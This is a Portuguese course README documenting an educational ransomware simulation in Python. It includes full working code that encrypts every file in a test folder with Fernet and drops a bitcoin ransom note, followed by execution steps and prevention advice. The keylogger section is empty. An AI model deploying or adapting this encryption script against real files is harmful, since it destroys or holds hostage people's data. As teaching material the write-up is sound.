# Simulação de Ransomware e Keylogger com Python

## Sobre o projeto

Este repositório reúne as atividades práticas desenvolvidas durante o desafio da [DIO](https://www.dio.me/), com o objetivo de compreender o funcionamento de ameaças digitais por meio de simulações educacionais utilizando Python.

O projeto aborda dois tipos de malware:

- **Ransomware:** simulação de criptografia de arquivos e criação de uma mensagem de resgate.
- **Keylogger:** estudo do funcionamento da captura de teclas em ambiente controlado.

As atividades têm finalidade exclusivamente educacional e são realizadas utilizando arquivos de teste e informações fictícias.

## Objetivos

- Compreender o funcionamento de um ransomware.
- Conhecer a biblioteca de criptografia Fernet do Python.
- Criar scripts para simular a criptografia de arquivos.
- Entender como funciona a captura de teclas por um keylogger.
- Identificar riscos e medidas de prevenção contra malwares.
- Documentar os experimentos e conhecimentos adquiridos durante as aulas.

## Ambiente utilizado

| Recurso | Descrição |
|---|---|
| Linguagem | Python |
| Biblioteca | Cryptography |
| Ferramenta | Editor de código Python |
| Sistema operacional | A documentar |

---

# 1. Ransomware

## Aula 1 — Construindo nosso ambiente

A primeira etapa consistiu na criação da estrutura de diretórios e dos arquivos que seriam utilizados na simulação do ransomware.

Foi criada uma pasta principal chamada `Malware`. Dentro dela, foi criada a pasta `test_files`, destinada a armazenar os arquivos fictícios que seriam utilizados nos testes.

### Estrutura inicial

```text
Malware/
│
└── test_files/
    ├── senhas.txt
    └── dados_confidenciais.txt
```

### Arquivos de teste

- `senhas.txt`: arquivo contendo algumas senhas fictícias para exemplificar informações que poderiam ser encontradas em um computador.
- `dados_confidenciais.txt`: arquivo com informações fictícias, representando dados de uma possível vítima.

Os arquivos foram criados exclusivamente para os experimentos, sem utilização de informações pessoais ou dados reais.

## Aula 2 — Criando as funções do ransomware

Após preparar o ambiente, foi criado o arquivo `ransomware.py` dentro da pasta principal `Malware`.

O objetivo foi desenvolver um script em Python capaz de gerar uma chave criptográfica, localizar os arquivos de teste, criptografar seu conteúdo e criar uma mensagem simulada de resgate.

### Código desenvolvido na aula

```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados! \n")
        f.write("Envie 1 bitcoin para o endereço X e envia o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")

    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)

    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

### Entendendo as funções

| Função | Finalidade |
|---|---|
| `gerar_chave()` | Gera uma chave Fernet e salva no arquivo `chave.key`. |
| `carregar_chave()` | Lê a chave criptográfica armazenada. |
| `criptografar_arquivo()` | Lê o conteúdo de um arquivo, criptografa e grava o conteúdo criptografado. |
| `encontrar_arquivos()` | Percorre o diretório informado e identifica os arquivos que serão utilizados na simulação. |
| `criar_mensagem_resgate()` | Cria um arquivo de texto com uma mensagem fictícia de resgate. |
| `main()` | Organiza e executa as etapas da simulação. |

### Bibliotecas utilizadas

**Cryptography — Fernet**

A biblioteca `cryptography` fornece recursos de criptografia para Python. Neste exercício, foi utilizado o módulo Fernet, que implementa criptografia simétrica autenticada.

A chave gerada é necessária para descriptografar os arquivos posteriormente.

**OS**

O módulo `os` foi utilizado para percorrer diretórios, localizar arquivos e montar seus caminhos.

## Aula 3 — Executando o script e criptografando os arquivos

Após desenvolver as funções do ransomware, foi realizada a execução do script pelo terminal do Python.

### Comando utilizado

Na aula, o comando apresentado foi:

```powershell
python .\ransoware.py
```

Após a correção do nome do arquivo para `ransomware.py`, o comando correspondente fica:

```powershell
python .\ransomware.py
```

### Resultado da execução

Durante a execução, o script realiza as seguintes operações:

1. Gera uma chave de criptografia utilizando Fernet.
2. Salva a chave no arquivo `chave.key`.
3. Localiza os arquivos presentes no diretório `test_files`.
4. Criptografa o conteúdo dos arquivos `senhas.txt` e `dados_confidenciais.txt`.
5. Cria o arquivo `LEIA ISSO.txt` com uma mensagem fictícia de resgate.

### Arquivos gerados

| Arquivo | Descrição |
|---|---|
| `chave.key` | Armazena a chave criptográfica necessária para a descriptografia. |
| `senhas.txt` | Arquivo de teste cujo conteúdo foi criptografado. |
| `dados_confidenciais.txt` | Arquivo de teste cujo conteúdo foi criptografado. |
| `LEIA ISSO.txt` | Mensagem simulada de resgate. |

### Estrutura do projeto após a execução

```text
Malware/
│
├── test_files/
│   ├── senhas.txt
│   └── dados_confidenciais.txt
│
├── ransomware.py
├── chave.key
└── LEIA ISSO.txt
```

### Entendendo o resultado

O exercício demonstra como um ransomware pode tornar arquivos inacessíveis por meio da criptografia e apresentar uma mensagem exigindo pagamento para supostamente recuperar os dados.

A chave `chave.key` é essencial para a recuperação dos arquivos neste experimento. Sua perda impede a descriptografia com o procedimento apresentado até aqui.

**Observação:** nesta etapa, foi apresentada a execução da criptografia. A função de descriptografia ainda será documentada quando for desenvolvida na sequência das aulas.

### Cuidados de segurança

- Executar os testes somente em ambiente controlado.
- Utilizar arquivos fictícios ou cópias de arquivos.
- Preservar a chave criptográfica.
- Não executar o script em diretórios que contenham documentos pessoais ou importantes.

---

# 2. Keylogger

Esta seção será preenchida conforme o avanço das aulas, documentando os conceitos, códigos utilizados, funcionamento e cuidados de segurança.

---

# 3. Medidas de prevenção e defesa

As atividades também permitem compreender a importância de medidas de proteção contra ameaças digitais.

Entre as principais medidas estão:

- **Antivírus e proteção de endpoints:** identificação e bloqueio de atividades maliciosas.
- **Firewall:** controle das conexões de entrada e saída.
- **Backups:** manutenção de cópias de segurança para recuperação de arquivos.
- **Atualizações:** correção de vulnerabilidades em sistemas e aplicativos.
- **Princípio do menor privilégio:** limitar permissões de usuários e programas.
- **Sandboxing:** execução de arquivos suspeitos em ambientes isolados.
- **Conscientização:** atenção a anexos, links e arquivos de origem desconhecida.

---

# 4. Conclusão

Este projeto tem como finalidade consolidar os conhecimentos adquiridos durante as aulas da DIO, utilizando Python para compreender, de maneira prática e controlada, o funcionamento de ameaças digitais.

As atividades serão documentadas progressivamente, incluindo códigos, explicações, resultados e capturas de tela dos experimentos.

---

## Referências

- [DIO — Digital Innovation One](https://www.dio.me/)
- [Python — Documentação oficial](https://docs.python.org/3/)
- [Cryptography — Documentação oficial](https://cryptography.io/en/latest/)
- [Fernet — Symmetric Encryption](https://cryptography.io/en/latest/fernet/)
